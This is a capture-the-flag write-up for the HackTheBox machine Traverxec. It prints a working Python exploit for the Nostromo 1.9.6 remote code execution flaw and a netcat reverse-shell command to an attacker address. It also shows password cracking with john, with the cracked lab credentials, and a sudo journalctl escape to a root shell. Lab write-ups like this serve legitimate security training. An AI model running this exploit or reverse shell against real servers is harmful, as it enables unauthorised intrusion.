---
title: "Traverxec HackTheBox Writeup: Nostromo RCE and journalctl Escalation"
description: >-
  Traverxec HackTheBox Easy Linux machine writeup covering Nostromo
  Exploitation, Abusing Nostromo HomeDirs Configuration, Exploiting Journalctl
  (Privilege Escalation), with practical enumeration, explo
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - linux
  - easy
  - traverxec
  - nostromo-exploitation
  - abusing-nostromo-homedirs-configuration
  - exploiting-journalctl-privilege-escalation
  - penetration-testing
  - privilege-escalation
---

# Traverxec

{% embed url="https://app.hackthebox.com/machines/217" %}

{% hint style="warning" %}
**Skills:**

* Nostromo Exploitation
* Abusing Nostromo HomeDirs Configuration
* Exploiting Journalctl (Privilege Escalation)
{% endhint %}

## Reconnaissance <a href="#reconnaissance" id="reconnaissance"></a>

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (2403).png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (2404).png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- -sS --open -vvv -n -Pn --min-rate 5000 10.10.10.165 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (2405).png" alt=""><figcaption></figcaption></figure>

**Open Port Analysis with extractPorts:**

Use the extractPorts function to display open ports in a concise format and copy them to the clipboard.

<figure><img src="../../../.gitbook/assets/image (2406).png" alt="" width="563"><figcaption></figcaption></figure>

**Port Version Scan with Nmap:**

Use Nmap to scan service versions and save the output in the "targeted" file:

<figure><img src="../../../.gitbook/assets/image (2407).png" alt=""><figcaption></figcaption></figure>

To resolve domain names into IP addresses via DNS, insert the domain name associated with its IP address into the `/etc/hosts` file.

<figure><img src="../../../.gitbook/assets/{80C4E6F1-B1A0-447E-AC4C-4F918462D536}.png" alt="" width="563"><figcaption></figcaption></figure>

## Port 80:

<figure><img src="../../../.gitbook/assets/{7EF12D3E-13E3-4CF6-8359-89892C20D858}.png" alt=""><figcaption></figcaption></figure>

Using `whatweb`, we identify Nostromo version 1.9.6:

<figure><img src="../../../.gitbook/assets/image (2409).png" alt=""><figcaption></figcaption></figure>

## Nostromo Exploitation

**Exploit Search**: On `searchploit`, find an RCE exploit for Nostromo 1.9.6 (CVE-2019-16278).

<figure><img src="../../../.gitbook/assets/image (2408).png" alt="" width="563"><figcaption></figcaption></figure>

Download the script on GitHub.

{% embed url="https://github.com/aN0mad/CVE-2019-16278-Nostromo_1.9.6-RCE" %}

**Script Execution**: Uses the following script to execute commands on the server

```python
import argparse
import socket

# Setup Argparse
parser = argparse.ArgumentParser(description="Exploit for CVE-2019-16278 - Nostromo 1.9.6 RCE")
parser.add_argument("-t", "--target", help="Remote host to target")
parser.add_argument("-p", "--port", help="Remote port to target")
parser.add_argument("-c", "--command", help="Command to execute on the server")
parser.add_argument("-b", "--bytes", help="The number of bytes to receive back in the response")

# Define and assign the variables
args = parser.parse_args()
TARGET = args.target
PORT = int(args.port)
COMMAND = args.command
BYTES = args.bytes

if BYTES is None:
    BYTES = 4096
else:
    BYTES = int(BYTES)

URL = "/.%0d./.%0d./.%0d./.%0d./bin/sh HTTP/1.0"

# Build and encode the payload
payload = (f"POST {URL}/r/n"
           "Content-Length: 1/r/n/r/n"
           f"echo/necho/n{COMMAND} 2>&1").encode()

# Create the socket and send the payload
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect((TARGET, PORT))
s.send(payload)

# Receive the response and close the socket
print(s.recv(1024).decode())  # Decode the bytes back to string for printing
print(s.recv(BYTES).decode())
s.close()
```

```bash
python exploit.py -t 10.10.10.165 -p 80 -c whoami
```

<figure><img src="../../../.gitbook/assets/image (2410).png" alt="" width="563"><figcaption></figcaption></figure>

**Reverse Shell Obtained**

```bash
python exploit.py -t 10.10.10.165 -p 80 -c bash -c 'nc -e /bin/bash 10.10.14.10 443'
```

```bash
sudo nc -nlvp 443
```

<figure><img src="../../../.gitbook/assets/image (2411).png" alt=""><figcaption></figcaption></figure>

#### Terminal Improvement

To make the terminal interactive:

```bash
script /dev/null -c bash
# Ctrl+Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

## Privilege Escalation <a href="#suid-privilege-escalation" id="suid-privilege-escalation"></a>

**Access to Nostromo Configuration Files**:

In the `nhttpd.conf` file, there is a directive indicating a file `.htpasswd` in `/var/nostromo/conf` which contains authentication information.

<figure><img src="../../../.gitbook/assets/image (2412).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2413).png" alt="" width="563"><figcaption></figcaption></figure>

`david:$1$e7NfNpNi$A6nCwOTqrNR2oDuIKirRZ/`

**Password Decryption**:

Use `john` to crack the password:

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

`david:Nowonly4me`

<figure><img src="../../../.gitbook/assets/image (2414).png" alt=""><figcaption></figcaption></figure>

### Nostromo HomeDirs Configuration

{% hint style="info" %}
**Background:** Nostromo is configured to allow users to host web content in a specified home directory, often as `public_www` in their home directory (`/home/[user]/public_www`). This configuration allows users to access their own pages via a URL like `http://traverxec.htb/~[user]`.
{% endhint %}

<figure><img src="../../../.gitbook/assets/image (2415).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2416).png" alt=""><figcaption></figcaption></figure>

Browsing this file, we also discover the mention of a `public_www` folder as the default location for users' web content.

<figure><img src="../../../.gitbook/assets/image (2417).png" alt=""><figcaption></figcaption></figure>

Going to `http://traverxec.htb/~david` we find a hidden folder `protected-file-area` containing a file `.tgz`.

<figure><img src="../../../.gitbook/assets/{90879795-388B-44B2-9028-CA16D112CAE2}.png" alt=""><figcaption></figcaption></figure>

**Downloading and Extracting Content:**

Download the `backup-ssh-identity-files.tgz` file:

<figure><img src="../../../.gitbook/assets/{FF58810F-36FF-466B-A751-D8B121742315}.png" alt=""><figcaption></figcaption></figure>

Let's extract the contents to recover an SSH key:

`tar -xzf backup-ssh-identity-files.tgz`

<figure><img src="../../../.gitbook/assets/image (2418).png" alt="" width="563"><figcaption></figcaption></figure>

### **SSH Key Decryption:**

The extracted SSH key is password protected. We use `ssh2john` to convert the key to the format usable by `john` and launch a brute force attack:

<figure><img src="../../../.gitbook/assets/{5368B79E-2E0F-45B7-8896-89E2EADC84F9}.png" alt="" width="371"><figcaption></figcaption></figure>

```bash
ssh2john id_rsa > id_rsa.hash
```

<figure><img src="../../../.gitbook/assets/image (2419).png" alt=""><figcaption></figcaption></figure>

```bash
john -w:/usr/share/SecLists/Passwords/Leaked-Databases/rockyou.txt id_rsa.hash
```

<figure><img src="../../../.gitbook/assets/image (2420).png" alt="" width="563"><figcaption></figcaption></figure>

Password found: `hunter`.

```bash
ssh -i id_rsa david@10.10.10.165
```

<figure><img src="../../../.gitbook/assets/image (2421).png" alt="" width="563"><figcaption></figcaption></figure>

### Flag user.txt

<figure><img src="../../../.gitbook/assets/image (2422).png" alt="" width="563"><figcaption></figcaption></figure>

## Exploiting Journalctl:

{% hint style="info" %}
We found a script, `server-stats.sh`, in the `/bin` directory. This script is configured to run the `/usr/bin/journalctl` command with sudo privileges. This means we can exploit this command to gain root privileges
{% endhint %}

<figure><img src="../../../.gitbook/assets/image (1141).png" alt=""><figcaption></figcaption></figure>

**Search for Vulnerability in GTFOBins:**

* Looking at GTFOBins, we discover that `journalctl` can be used to elevate privileges by issuing a shell command.

{% embed url="https://gtfobins.github.io/gtfobins/journalctl/" %}

<figure><img src="../../../.gitbook/assets/{8538B02D-B4A2-4564-8B19-6F13D68A4D62}.png" alt=""><figcaption></figcaption></figure>

**Conditions of Execution:**

To trigger this exploitation, you must restrict the size of the terminal window in order to activate the `less` paging mode in `journalctl`. This mode allows you to execute shell commands via `!`.

```bash
/usr/bin/sudo /usr/bin/journalctl -n5 -unostromo.service
```

<figure><img src="../../../.gitbook/assets/image (1142).png" alt=""><figcaption></figcaption></figure>

Once in `less` mode, enter the following command to obtain a root shell:

```bash
!/bin/sh
```

<figure><img src="../../../.gitbook/assets/image (1143).png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (1144).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{B46E9EDF-28EB-4C14-BBEA-7C138AEEEF6F}.png" alt="" width="518"><figcaption></figcaption></figure>
